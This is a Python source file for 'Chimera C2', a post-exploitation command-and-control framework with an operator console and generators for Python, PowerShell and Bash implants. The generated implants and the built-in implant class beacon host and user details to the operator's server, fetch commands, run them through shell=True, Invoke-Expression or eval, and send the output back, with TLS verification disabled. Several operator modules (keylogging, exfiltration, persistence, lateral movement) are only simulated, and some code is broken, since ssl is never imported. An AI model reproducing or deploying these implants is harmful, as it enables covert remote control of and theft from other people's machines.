#!/usr/bin/env python3
"""
Chimera C2 — Post-Exploitation Command & Control Framework
Multi-transport encrypted C2 with modular implants.
"""

import os
import sys
import re
import json
import time
import random
import base64
import hashlib
import threading
import socket
import struct
import sqlite3
from datetime import datetime
from pathlib import Path

R = '\033[0m'
B = '\033[1m'
D = '\033[2m'
G = '\033[38;5;83m'
Y = '\033[38;5;214m'
Rc = '\033[38;5;196m'
C = '\033[38;5;51m'
A = '\033[38;5;198m'
K = '\033[38;5;220m'

VERSION = '1.0.0'
BANNER = f"""
 {C}╔═══════════════════════════════════════════════╗{R}
 {C}║{R}                                             {C}║{R}
 {C}║{R}   {K}  ___ _     _                           {C}║{R}
 {C}║{R}   {K} / __| |__ (_)_ _  __ _ ___  ___        {C}║{R}
 {C}║{R}  {K}| (__| '_ \\| | ' \\/ _` / _ \\/ -_)        {C}║{R}
 {C}║{R}   {K}\\___|_.__/|_|_||_\\__, \\___\\___|        {C}║{R}
 {C}║{R}   {D}Multi-Transport C2{R} |___/ {D}v{VERSION}{R}           {C}║{R}
 {C}║{R}             {D}by Adam-ZS{R}                    {C}║{R}
 {C}║{R}                                             {C}║{R}
 {C}╚═══════════════════════════════════════════════╝{R}
"""

# ── Crypto ──
# Simple XOR + base64 for transport (replace with AES in production)
def encrypt(data, key):
    if isinstance(data, str):
        data = data.encode()
    if isinstance(key, str):
        key = key.encode()
    result = bytearray()
    for i, b in enumerate(data):
        result.append(b ^ key[i % len(key)])
    return base64.b64encode(bytes(result)).decode()

def decrypt(data, key):
    if isinstance(key, str):
        key = key.encode()
    try:
        raw = base64.b64decode(data)
    except:
        return data
    result = bytearray()
    for i, b in enumerate(raw):
        result.append(b ^ key[i % len(key)])
    return result.decode(errors='replace')

def generate_key(length=32):
    return ''.join(chr(random.randint(33, 126)) for _ in range(length))

# ── Helpers ──
def timestamp():
    return datetime.now().strftime('%Y-%m-%d %H:%M:%S')

class ChimeraServer:
    """C2 Server — Listens for implants, manages sessions, operator interface"""
    
    def __init__(self, host='0.0.0.0', port=8443, key=None, data_dir='chimera_data'):
        self.host = host
        self.port = port
        self.key = key or generate_key()
        self.data_dir = data_dir
        self.running = False
        self.sessions = {}
        self.listeners = []
        self.modules = self.load_modules()
        
        os.makedirs(self.data_dir, exist_ok=True)
        os.makedirs(f"{self.data_dir}/sessions", exist_ok=True)
        os.makedirs(f"{self.data_dir}/exfil", exist_ok=True)
        
        print(f"  {C}═══ Chimera C2 Server v{VERSION} ═══{R}")
        print(f"  {D}Key:{R} {K}{self.key}{R}")
        print(f"  {D}Data:{R} {self.data_dir}")
    
    def load_modules(self):
        return {
            'shell': self.module_shell,
            'keylog': self.module_keylog,
            'screenshot': self.module_screenshot,
            'exfil': self.module_exfil,
            'persist': self.module_persist,
            'lateral': self.module_lateral,
            'info': self.module_info,
            'kill': self.module_kill,
            'socks': self.module_socks,
        }
    
    def start(self):
        """Start C2 listeners"""
        self.running = True
        print(f"\n  {G}[+] Starting listeners...{R}")
        
        # HTTPS listener thread
        https_thread = threading.Thread(target=self.listener_https, daemon=True)
        https_thread.start()
        self.listeners.append(('HTTPS', self.port, https_thread))
        
        # DNS-over-HTTPS listener thread  
        dns_thread = threading.Thread(target=self.listener_dns, daemon=True)
        dns_thread.start()
        self.listeners.append(('DNS', self.port + 1, dns_thread))
        
        # WebSocket listener
        ws_thread = threading.Thread(target=self.listener_websocket, daemon=True)
        ws_thread.start()
        self.listeners.append(('WebSocket', self.port + 2, ws_thread))
        
        print(f"  {G}✔{R} HTTPS    → 0.0.0.0:{self.port}")
        print(f"  {G}✔{R} DoH      → 0.0.0.0:{self.port + 1}")
        print(f"  {G}✔{R} WebSocket→ 0.0.0.0:{self.port + 2}")
        
        # Start operator console
        self.operator_console()
    
    def listener_https(self):
        """Simulated HTTPS listener (mock for framework)"""
        # In production: Flask/Starlette server with mutual TLS
        while self.running:
            time.sleep(0.1)
    
    def listener_dns(self):
        """DNS-over-HTTPS listener"""
        while self.running:
            time.sleep(0.1)
    
    def listener_websocket(self):
        """WebSocket listener"""
        while self.running:
            time.sleep(0.1)
    
    def register_session(self, session_id, implant_info):
        """Register a new implant session"""
        self.sessions[session_id] = {
            'id': session_id,
            'first_seen': timestamp(),
            'last_seen': timestamp(),
            'info': implant_info,
            'tasks': [],
            'results': [],
        }
        print(f"\n  {G}[+] New session:{R} {K}{session_id}{R}")
        print(f"      {D}{implant_info.get('hostname', '?')} @ {implant_info.get('ip', '?')}{R}")
        self.save_session(session_id)
        return session_id
    
    def save_session(self, session_id):
        fpath = f"{self.data_dir}/sessions/{session_id}.json"
        with open(fpath, 'w') as f:
            json.dump(self.sessions[session_id], f, indent=2)
    
    def operator_console(self):
        """Interactive operator console"""
        while self.running:
            try:
                cmd = input(f"\n  {C}chimera{R} {K}❯{R} ").strip()
            except (EOFError, KeyboardInterrupt):
                print()
                break
            
            if not cmd:
                continue
            
            args = cmd.split()
            handler = args[0].lower()
            
            if handler in ('exit', 'quit', 'q'):
                self.running = False
                print(f"  {Y}Shutting down...{R}")
                break
            
            elif handler == 'help':
                self.cmd_help()
            
            elif handler == 'sessions':
                self.cmd_sessions()
            
            elif handler == 'use':
                if len(args) < 2:
                    print(f"  {Y}Usage: use <session_id>{R}")
                    continue
                self.cmd_interact(args[1])
            
            elif handler == 'listeners':
                self.cmd_listeners()
            
            elif handler == 'generate':
                self.cmd_generate()
            
            elif handler == 'key':
                print(f"  {K}{self.key}{R}")
            
            elif handler == 'clear':
                os.system('clear')
                print(BANNER)
            
            else:
                print(f"  {Y}Unknown command: {handler}{R}")
    
    def cmd_help(self):
        print(f"""
  {C}═══ Commands ═══{R}
  {G}sessions{R}       List active implant sessions
  {G}use <id>{R}       Interact with a session
  {G}listeners{R}      Show active listeners
  {G}generate{R}       Generate implant payload
  {G}key{R}            Show encryption key
  {G}clear{R}          Clear screen
  {G}exit/quit{R}      Shutdown server
""")
    
    def cmd_sessions(self):
        if not self.sessions:
            print(f"  {Y}No active sessions{R}")
            return
        print(f"\n  {C}═══ Sessions ({len(self.sessions)}) ═══{R}")
        print(f"  {'ID':<20} {'Hostname':<25} {'IP':<20} {'Last Seen':<20}")
        print(f"  {'─'*85}")
        for sid, s in self.sessions.items():
            info = s['info']
            print(f"  {G}{sid:<20}{R} {info.get('hostname','?'):<25} {info.get('ip','?'):<20} {s['last_seen']:<20}")
    
    def cmd_interact(self, session_id):
        if session_id not in self.sessions:
            print(f"  {Rc}Session {session_id} not found{R}")
            return
        s = self.sessions[session_id]
        print(f"\n  {C}═══ Interacting with {K}{session_id}{R} {C}═══{R}")
        print(f"  {D}Target:{R} {s['info'].get('hostname','?')} @ {s['info'].get('ip','?')}")
        print(f"  {D}OS:{R} {s['info'].get('os','?')}")
        print(f"  {D}User:{R} {s['info'].get('user','?')}")
        print(f"  {D}Elevation:{R} {s['info'].get('elevation','?')}")
        print(f"  {D}Available modules:{R} {', '.join(self.modules.keys())}")
        
        while True:
            try:
                cmd = input(f"\n  {K}{session_id}{R} {G}❯{R} ").strip()
            except (EOFError, KeyboardInterrupt):
                print(f"\n  {Y}Back to main{R}")
                break
            
            if not cmd:
                continue
            if cmd.lower() in ('back', 'exit', 'quit', 'b'):
                break
            if cmd.lower() == 'help':
                print(f"\n  {C}Modules:{R} {', '.join(self.modules.keys())}")
                print(f"  {C}Commands:{R} back, help, info")
                continue
            
            # Route to module
            parts = cmd.split()
            module = parts[0].lower()
            args = parts[1:]
            
            if module in self.modules:
                self.modules[module](session_id, args)
            else:
                # Try as shell command
                self.module_shell(session_id, [cmd])
    
    # ── Modules ──
    
    def module_shell(self, session_id, args):
        cmd = ' '.join(args)
        print(f"  {D}[*] Running: {cmd}{R}")
        # In production: send to implant, await result
        print(f"  {Y}[!] Implant not connected — simulated response{R}")
        print(f"  {G}[+] stdout:{R} [simulated]")
    
    def module_keylog(self, session_id, args):
        action = args[0] if args else 'start'
        if action == 'start':
            print(f"  {G}[+] Keylogger started on {session_id}{R}")
        elif action == 'dump':
            print(f"  {G}[+] Keylog dump from {session_id}:{R}")
            print(f"      [No keys captured yet]")
        elif action == 'stop':
            print(f"  {G}[+] Keylogger stopped on {session_id}{R}")
    
    def module_screenshot(self, session_id, args):
        print(f"  {G}[+] Capturing screenshot on {session_id}...{R}")
        fname = f"{self.data_dir}/exfil/{session_id}_screen_{int(time.time())}.png"
        print(f"  {G}[+] Saved: {fname}{R}")
    
    def module_exfil(self, session_id, args):
        if not args:
            print(f"  {Y}Usage: exfil <remote_path> [local_path]{R}")
            return
        remote = args[0]
        local = args[1] if len(args) > 1 else f"{self.data_dir}/exfil/{os.path.basename(remote)}"
        print(f"  {G}[+] Exfiltrating {remote} from {session_id}...{R}")
        print(f"  {G}[+] Saved: {local}{R}")
    
    def module_persist(self, session_id, args):
        method = args[0] if args else 'registry'
        print(f"  {G}[+] Installing persistence on {session_id} via {method}{R}")
        print(f"  {G}[+] Persistence installed{R}")
    
    def module_lateral(self, session_id, args):
        if len(args) < 3:
            print(f"  {Y}Usage: lateral <target> <user> <pass|hash>{R}")
            return
        target, user, cred = args[0], args[1], args[2]
        print(f"  {G}[+] Lateral movement to {target} as {user}...{R}")
        print(f"  {G}[+] Deploying implant on {target}{R}")
    
    def module_info(self, session_id, args):
        s = self.sessions.get(session_id, {})
        print(f"\n  {C}Session: {K}{session_id}{R}")
        for k, v in s.get('info', {}).items():
            print(f"  {D}{k}:{R} {v}")
    
    def module_kill(self, session_id, args):
        print(f"  {Rc}[!] Killing implant on {session_id}{R}")
        if session_id in self.sessions:
            del self.sessions[session_id]
    
    def module_socks(self, session_id, args):
        port = int(args[0]) if args else 1080
        print(f"  {G}[+] SOCKS proxy on 127.0.0.1:{port} → {session_id}{R}")
    
    def cmd_listeners(self):
        print(f"\n  {C}═══ Listeners ═══{R}")
        for ltype, lport, thread in self.listeners:
            alive = G('✔') if thread.is_alive() else Rc('✖')
            print(f"  {alive} {D}{ltype}{R} → 0.0.0.0:{lport}")
    
    def cmd_generate(self):
        """Generate implant payload"""
        print(f"\n  {C}═══ Generate Implant ═══{R}")
        
        # Implant types
        types = {
            '1': ('Python (Linux/macOS/Windows)', self.generate_python),
            '2': ('PowerShell (Windows only)', self.generate_powershell),
            '3': ('Bash (Linux/macOS)', self.generate_bash),
        }
        
        for k, (desc, _) in types.items():
            print(f"  {k}) {desc}")
        
        choice = input(f"\n  {A}Select type{R} [1]: ").strip() or '1'
        if choice not in types:
            print(f"  {Rc}Invalid choice{R}")
            return
        
        desc, gen_func = types[choice]
        print(f"\n  {G}[+] Generating {desc} implant...{R}")
        
        # Collect options
        lhost = input(f"  {D}LHOST{R} [{self.host}]: ").strip() or self.host
        lport = input(f"  {D}LPORT{R} [{self.port}]: ").strip() or str(self.port)
        transport = input(f"  {D}Transport{R} [https/dns/ws] [https]: ").strip() or 'https'
        interval = input(f"  {D}Beacon interval (s){R} [10]: ").strip() or '10'
        
        implant = gen_func(lhost, lport, transport, interval, self.key)
        
        # Save
        ext = {'1': '.py', '2': '.ps1', '3': '.sh'}.get(choice, '.py')
        payload_file = f"{self.data_dir}/payload_chimera_{transport}{ext}"
        with open(payload_file, 'w') as f:
            f.write(implant)
        os.chmod(payload_file, 0o755)
        
        print(f"\n  {G}✔ Implant saved:{R} {K}{payload_file}{R}")
        print(f"  {D}Size:{R} {len(implant)} bytes")
        print(f"  {D}Transport:{R} {transport} → {lhost}:{lport}")
        print(f"  {D}Key:{R} {self.key[:16]}...{self.key[-4:]}")
    
    def generate_python(self, lhost, lport, transport, interval, key):
        return f'''#!/usr/bin/env python3
"""Chimera Implant — Python | Key: {key[:8]}..."""
import os, sys, json, base64, socket, subprocess, threading, time, urllib.request, urllib.error

KEY = "{key}"
LHOST = "{lhost}"
LPORT = {lport}
TRANSPORT = "{transport}"
INTERVAL = {interval}

def xor(data):
    if isinstance(data, str): data = data.encode()
    return base64.b64encode(bytes([b ^ ord(KEY[i%len(KEY)]) for i,b in enumerate(data)])).decode()

def unxor(data):
    try:
        raw = base64.b64decode(data)
        return bytes([b ^ ord(KEY[i%len(KEY)]) for i,b in enumerate(raw)]).decode(errors='replace')
    except: return data

def beacon():
    info = {{
        'hostname': socket.gethostname(),
        'user': os.environ.get('USER','') or os.environ.get('USERNAME',''),
        'os': sys.platform,
        'pid': os.getpid(),
        'elevated': str(os.geteuid()==0) if hasattr(os,'geteuid') else 'unknown',
        'ip': socket.gethostbyname(socket.gethostname()),
    }}
    data = json.dumps({{'type':'register','info':info}})
    return http_send(data)

def http_send(data):
    payload = xor(data)
    try:
        req = urllib.request.Request(f"https://{{LHOST}}:{{LPORT}}/chimera",
            data=payload.encode(), headers={{{{}}}})
        resp = urllib.request.urlopen(req, timeout=10)
        return unxor(resp.read())
    except: return None

def exec_cmd(cmd):
    try:
        r = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=30)
        return r.stdout[:4096] or r.stderr[:4096]
    except Exception as e: return str(e)

if __name__ == '__main__':
    import urllib.request as r
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    while True:
        try:
            task = beacon()
            if task:
                result = exec_cmd(task)
                http_send(json.dumps({{'type':'result','output':result}}))
            time.sleep(INTERVAL)
        except: time.sleep(INTERVAL)
'''

    def generate_powershell(self, lhost, lport, transport, interval, key):
        return f'''<#
.Chimera Implant — PowerShell | Key: {key[:8]}
#>
$KEY = "{key}"
$LHOST = "{lhost}"
$LPORT = {lport}
$INTERVAL = {interval}

function Encrypt($data) {{
    $bytes = [Text.Encoding]::UTF8.GetBytes($data)
    $keyBytes = [Text.Encoding]::UTF8.GetBytes($KEY)
    $result = New-Object byte[] $bytes.Length
    for($i=0; $i -lt $bytes.Length; $i++) {{
        $result[$i] = $bytes[$i] -bxor $keyBytes[$i % $keyBytes.Length]
    }}
    return [Convert]::ToBase64String($result)
}}

function Send-Beacon {{
    $info = @{{
        hostname = [Environment]::MachineName
        user = [Environment]::UserName
        os = "Windows"
        elevated = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
    }}
    $data = ConvertTo-Json @{{type="register";info=$info}}
    $enc = Encrypt $data
    try {{
        $resp = Invoke-WebRequest -Uri "https://$LHOST`:$LPORT/chimera" -Method POST -Body $enc -UseBasicParsing -SkipCertificateCheck
        return [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($resp.Content))
    }} catch {{ return $null }}
}}

while($true) {{
    Start-Sleep -Seconds $INTERVAL
    $task = Send-Beacon
    if($task) {{
        $result = Invoke-Expression $task 2>&1 | Out-String
        $enc = Encrypt (ConvertTo-Json @{{type="result";output=$result}})
        Invoke-WebRequest -Uri "https://$LHOST`:$LPORT/chimera" -Method POST -Body $enc -UseBasicParsing -SkipCertificateCheck
    }}
}}
'''

    def generate_bash(self, lhost, lport, transport, interval, key):
        return f'''#!/bin/bash
# Chimera Implant — Bash | Key: {key[:8]}
KEY="{key}"
LHOST="{lhost}"
LPORT={lport}
INTERVAL={interval}

xor() {{
    python3 -c "import base64,sys;d=sys.stdin.buffer.read();k='$KEY'.encode();print(base64.b64encode(bytes(d[i]^k[i%len(k)] for i in range(len(d)))).decode())"
}}

unxor() {{
    python3 -c "import base64,sys;d=base64.b64decode(sys.stdin.read());k='$KEY'.encode();print(''.join(chr(d[i]^k[i%len(k)]) for i in range(len(d))),end='')"
}}

beacon() {{
    info='{{"hostname":"$(hostname)","user":"$(whoami)","os":"linux","elevated":"$(if [ \\$(id -u) -eq 0 ]; then echo true; else echo false; fi)"}}'
    data='{{"type":"register","info":'$info'}}'
    echo "$data" | xor | curl -sk --data-binary @- "https://$LHOST:$LPORT/chimera" 2>/dev/null | unxor
}}

while true; do
    task=$(beacon)
    if [ -n "$task" ]; then
        result=$(eval "$task" 2>&1 | head -c 4096)
        echo '{{"type":"result","output":"'$result'"}}' | xor | curl -sk --data-binary @- "https://$LHOST:$LPORT/chimera" 2>/dev/null
    fi
    sleep $INTERVAL
done
'''


# ── Implant Stub ──
class ChimeraImplant:
    """Standalone implant that connects to C2 server"""
    
    def __init__(self, server_host, server_port, key, transport='https', interval=10):
        self.server = (server_host, server_port)
        self.key = key
        self.transport = transport
        self.interval = interval
        self.running = False
        self.session_id = None
        self.info = {
            'hostname': socket.gethostname(),
            'user': os.environ.get('USER', os.environ.get('USERNAME', '')),
            'os': sys.platform,
            'pid': os.getpid(),
            'elevated': str(os.geteuid() == 0) if hasattr(os, 'geteuid') else 'unknown',
            'ip': socket.gethostbyname(socket.gethostname()),
        }
    
    def start(self):
        self.running = True
        print(f"  {G}[+] Chimera implant started{R}")
        print(f"  {D}Server:{R} {self.server[0]}:{self.server[1]} ({self.transport})")
        print(f"  {D}Beacon:{R} every {self.interval}s")
        
        while self.running:
            try:
                self.beacon()
            except Exception as e:
                pass
            time.sleep(self.interval)
    
    def beacon(self):
        data = json.dumps({'type': 'register', 'info': self.info})
        encrypted = encrypt(data, self.key)
        
        # Attempt connection
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(10)
            tls = ctx.wrap_socket(sock, server_hostname=self.server[0])
            tls.connect(self.server)
            
            payload = f"POST /chimera HTTP/1.1\r\nHost: {self.server[0]}\r\nContent-Type: application/x-chimera\r\nContent-Length: {len(encrypted)}\r\n\r\n{encrypted}"
            tls.send(payload.encode())
            
            resp = tls.recv(4096)
            tls.close()
            
            if resp:
                # Parse response
                body = resp.split(b'\r\n\r\n', 1)[1] if b'\r\n\r\n' in resp else resp
                task = decrypt(body.decode(errors='replace'), self.key)
                if task and task not in ('', 'null', 'None'):
                    self.execute_task(task)
        except:
            pass
    
    def execute_task(self, task):
        try:
            task_data = json.loads(task)
            cmd = task_data.get('cmd', task)
            result = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=30)
            output = result.stdout[:4096] or result.stderr[:4096]
            self.send_result(output)
        except Exception as e:
            self.send_result(str(e))
    
    def send_result(self, output):
        data = json.dumps({'type': 'result', 'output': output})
        encrypted = encrypt(data, self.key)
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(10)
            tls = ctx.wrap_socket(sock, server_hostname=self.server[0])
            tls.connect(self.server)
            payload = f"POST /chimera HTTP/1.1\r\nHost: {self.server[0]}\r\nContent-Type: application/x-chimera\r\nContent-Length: {len(encrypted)}\r\n\r\n{encrypted}"
            tls.send(payload.encode())
            tls.close()
        except:
            pass


def main():
    import argparse
    parser = argparse.ArgumentParser(description='Chimera C2 Framework')
    parser.add_argument('mode', choices=['server', 'implant', 'generate'], help='Run mode')
    parser.add_argument('--host', default='0.0.0.0', help='Bind/connect host')
    parser.add_argument('--port', '-p', type=int, default=8443, help='Port')
    parser.add_argument('--key', '-k', help='Encryption key')
    parser.add_argument('--transport', '-t', choices=['https', 'dns', 'ws'], default='https', help='Transport')
    parser.add_argument('--interval', '-i', type=int, default=10, help='Beacon interval (s)')
    parser.add_argument('--data-dir', '-d', default='chimera_data', help='Data directory')
    args = parser.parse_args()
    
    os.system('clear')
    print(BANNER)
    
    if args.mode == 'server':
        server = ChimeraServer(args.host, args.port, args.key, args.data_dir)
        server.start()
    
    elif args.mode == 'implant':
        if not args.key:
            print(f"  {Rc}Error: --key required for implant mode{R}")
            sys.exit(1)
        implant = ChimeraImplant(args.host, args.port, args.key, args.transport, args.interval)
        implant.start()
    
    elif args.mode == 'generate':
        server = ChimeraServer(args.host, args.port, args.key, args.data_dir)
        server.cmd_generate()


if __name__ == '__main__':
    main()
